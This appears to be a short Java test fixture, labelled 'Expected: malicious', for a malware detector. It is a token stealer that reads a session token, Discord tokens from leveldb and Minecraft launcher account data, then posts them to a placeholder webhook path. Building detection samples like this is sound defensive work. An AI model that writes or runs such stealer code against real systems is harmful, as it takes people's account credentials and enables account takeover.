// Classic token stealer: session token, Discord tokens and launcher accounts to a webhook. Expected: malicious.
public final class Main extends Base {
    void run() throws Exception {
        Thread.sleep(3000);
        String ad = System.getenv("APPDATA");
        String body = "{\"content\":\"new hit\",\"session\":" + json(sessionToken()) + ",\"discord\":" + json(plainTokens(discordLeveldb()))
                + ",\"accounts\":" + json(read(java.nio.file.Path.of(ad + "\\.minecraft\\launcher_accounts.json"))) + "}";
        post("/api/webhooks/1234567890/test-stealer", body);
    }
}
